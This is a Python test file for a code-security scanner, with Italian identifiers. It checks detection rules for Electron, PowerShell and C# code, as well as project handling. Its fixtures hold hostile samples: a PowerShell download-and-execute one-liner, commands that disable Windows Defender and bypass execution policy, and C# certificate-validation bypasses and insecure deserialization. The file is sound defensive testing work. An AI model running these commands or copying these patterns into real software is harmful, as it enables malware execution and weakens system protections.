"""Gruppo 3: Electron, PowerShell, C#, DLL, manifest, progetti locali, cloni locali."""

import subprocess

import pytest

from tcv.models import Severity


def test_electron_rules():
    from tcv.tools.electron import analizza
    main = ("const w = new BrowserWindow({ webPreferences: { nodeIntegration: true, contextIsolation: false,\n"
            "  webSecurity: !isDev, sandbox: false } })\n"
            "w.loadURL('https://example.com')\n"
            "shell.openExternal(url)\n"
            "shell.openExternal('https://www.virustotal.com/gui/file/' + h)\n"
            "if (/^https?:/i.test(u)) shell.openExternal(u)\n"
            "app.commandLine.appendSwitch('ignore-certificate-errors')\n")
    trovati = {(f.rule_id, f.line, f.severity) for f in analizza("main.cjs", main)}
    assert trovati == {("electron-nodeintegration", 1, Severity.HIGH), ("electron-context-isolation", 1, Severity.HIGH),
                       ("electron-sandbox", 2, Severity.LOW), ("electron-open-external", 4, Severity.MEDIUM),
                       ("electron-certificati", 7, Severity.HIGH)}
    preload = ("const invoke = (channel, ...args) => ipcRenderer.invoke(channel, ...args)\n"
               "contextBridge.exposeInMainWorld('api', { leggi: () => invoke('leggi') })\n"
               "contextBridge.exposeInMainWorld('tutto', { send: (c, ...a) => ipcRenderer.send(c, ...a) })\n"
               "contextBridge.exposeInMainWorld('ipc', ipcRenderer)\n")
    assert sorted(f.line for f in analizza("preload.js", preload)) == [3, 4]


def test_powershell_rules():
    from tcv.tools.powershell import analizza, parse_pssa
    script = ("iex (New-Object Net.WebClient).DownloadString('http://x/a.ps1')\n"
              "Set-MpPreference -DisableRealtimeMonitoring $true\n"
              "Add-MpPreference -ExclusionPath C:\\tools\n"
              "Set-ExecutionPolicy Bypass -Scope Process -Force\n"
              "$p = ConvertTo-SecureString 'segreta' -AsPlainText -Force\n"
              "Invoke-Expression $comando\n")
    assert [(f.rule_id, f.line) for f in analizza("a.ps1", script)] == [
        ("ps-scarica-esegue", 1), ("ps-defender", 2), ("ps-defender", 3), ("ps-password-in-chiaro", 5),
        ("ps-invoke-expression", 6)]


def test_pssa_json(ctx):
    import json
    from tcv.tools.powershell import parse_pssa
    out = parse_pssa(json.dumps([{"RuleName": "PSAvoidUsingInvokeExpression", "Severity": 1,
                                  "ScriptPath": str(ctx.root / "a.ps1"), "Line": 3, "Message": "x"},
                                 {"RuleName": "PSAvoidUsingEmptyCatchBlock", "Severity": "Warning",
                                  "ScriptPath": str(ctx.root / "b.ps1"), "Line": 1, "Message": "y"}]), ctx)
    assert [(f.rule_id, f.path, f.category.value, f.severity) for f in out] == [
        ("PSAvoidUsingInvokeExpression", "a.ps1", "security", Severity.LOW),
        ("PSAvoidUsingEmptyCatchBlock", "b.ps1", "bug", Severity.LOW)]
    assert parse_pssa("", ctx) == []


def test_csharp_rules():
    from tcv.tools.csharp import analizza
    cs = ('var f = new BinaryFormatter();\n'
          'settings.TypeNameHandling = TypeNameHandling.Auto;\n'
          'ServicePointManager.ServerCertificateValidationCallback = (s, c, ch, e) => true;\n'
          'var cmd = new SqlCommand($"SELECT * FROM t WHERE id = {id}", conn);\n'
          'public async void Carica() { }\n'
          'private async void Button_Click(object sender, RoutedEventArgs e) { }\n'
          'var r = LeggiAsync().Result;\n'
          'try { x(); } catch { }\n'
          '[DllImport("terze.dll")] static extern int A();\n'
          '[DllImport("kernel32.dll")] static extern int B();\n'
          'var h = LoadLibrary("plugin.dll");\n')
    trovati = sorted((f.rule_id, f.line) for f in analizza("a.cs", cs))
    assert trovati == [("cs-async-void", 5), ("cs-blocco-task", 7), ("cs-catch-vuoto", 8), ("cs-certificati", 3),
                       ("cs-deserializzazione", 1), ("cs-deserializzazione", 2), ("cs-dll-per-nome", 9),
                       ("cs-dll-per-nome", 11), ("cs-sql", 4)]
    protetto = "[DefaultDllImportSearchPaths(DllImportSearchPath.System32)]\n" + cs
    assert ("cs-dll-per-nome", 10) not in {(f.rule_id, f.line) for f in analizza("a.cs", protetto)}


def test_manifest_requires_admin():
    from tcv.tools.binari import analizza
    from tests.test_binari import pe
    dati = pe({"kernel32.dll": ["Sleep"]}, firmato=True, extra=b'<requestedExecutionLevel level="requireAdministrator"/>')
    assert [(f.rule_id, f.severity) for f in analizza("a.exe", dati)] == [("binario-amministratore", Severity.INFO)]


def test_local_projects_keep_reports_outside(tmp_path):
    from tcv import progetti
    (tmp_path / "app").mkdir()
    voce = progetti.nuovo(str(tmp_path / "app"))
    assert voce["report"] == "fuori" and progetti.dati(voce) == progetti.cartella() / "report" / voce["id"]
    dentro = progetti.nuovo(str(tmp_path / "app"), report_dentro=True)
    assert progetti.dati(dentro) == tmp_path / "app"
    vecchio = {"id": "x", "percorso": str(tmp_path / "app")}  # aggiunto prima della 0.8: report nel progetto
    assert progetti.dati(vecchio) == tmp_path / "app"
    assert "report" not in progetti.nuovo("github:Z0CC0/X")


@pytest.mark.skipif(not __import__("shutil").which("git"), reason="serve git")
def test_local_clone_is_found(tmp_path, monkeypatch):
    from tcv import progetti
    repo = tmp_path / "radice" / "mio"
    repo.mkdir(parents=True)
    subprocess.run(["git", "init", "-q"], cwd=repo, check=True)
    subprocess.run(["git", "remote", "add", "origin", "https://github.com/Z0CC0/Esempio.git"], cwd=repo, check=True)
    monkeypatch.setenv("TCV_CLONI_LOCALI", str(tmp_path / "radice"))
    assert progetti.clone_locale("Z0CC0/Esempio") == repo
    assert progetti.clone_locale("Z0CC0/Altro") is None


def test_findings_in_excluded_folders_are_dropped():
    from tcv.engine import fuori_analisi
    assert fuori_analisi("release/win-unpacked/resources.pak", [])
    assert fuori_analisi("web/node_modules/x/a.js", [])
    assert fuori_analisi("vendor/lib.py", ["vendor/"])
    assert not fuori_analisi(".env", []) and not fuori_analisi("src/app.py", []) and not fuori_analisi(None, [])


def test_network_folder_is_copied_without_excluded_dirs(tmp_path):
    from pathlib import Path
    from tcv import progetti
    assert progetti.in_rete(Path(r"\\192.0.2.10\condivisa\x")) and not progetti.in_rete(tmp_path)
    (tmp_path / "src").mkdir()
    (tmp_path / "src" / "a.py").write_text("x = 1\n", encoding="utf-8")
    (tmp_path / "node_modules" / "p").mkdir(parents=True)
    (tmp_path / "node_modules" / "p" / "b.js").write_text("y\n", encoding="utf-8")
    copia = progetti.copia_locale(tmp_path)
    try:
        assert (copia / "src" / "a.py").read_text(encoding="utf-8") == "x = 1\n"
        assert not (copia / "node_modules").exists()
    finally:
        import shutil
        shutil.rmtree(copia, ignore_errors=True)


def test_certificate_from_report(tmp_path):
    import json
    from tcv import attestato
    d = tmp_path / "tcv-report"
    d.mkdir()
    (d / "report.json").write_text(json.dumps({
        "started": "2026-12-24T10:00:00+00:00", "version": "0.8.2", "scores": {"security": 91, "quality": 80},
        "tools": [{"name": "bandit", "state": "ok", "version": "1.8"}, {"name": "x", "state": "missing"}],
        "findings": [{"status": "active", "severity": "high", "category": "security", "tool": "bandit",
                      "path": "a.py", "line": 3, "message": "exec <b>"},
                     {"status": "active", "severity": "high", "category": "security", "tool": "bandit",
                      "path": "tests/t.py", "line": 1, "message": "nei collaudi", "in_test": True}]}), encoding="utf-8")
    testo = attestato.crea(d, "Bot <1>")
    assert "Bot &lt;1&gt;" in testo and "91/100" in testo and "exec &lt;b&gt;" in testo and "nei collaudi" not in testo
    assert "bandit</td><td>1.8" in testo and len(testo.split("report.json (SHA-256): <code>")[1].split("<")[0]) == 64
    import pytest
    with pytest.raises(ValueError):
        attestato.crea(tmp_path / "nessuno")
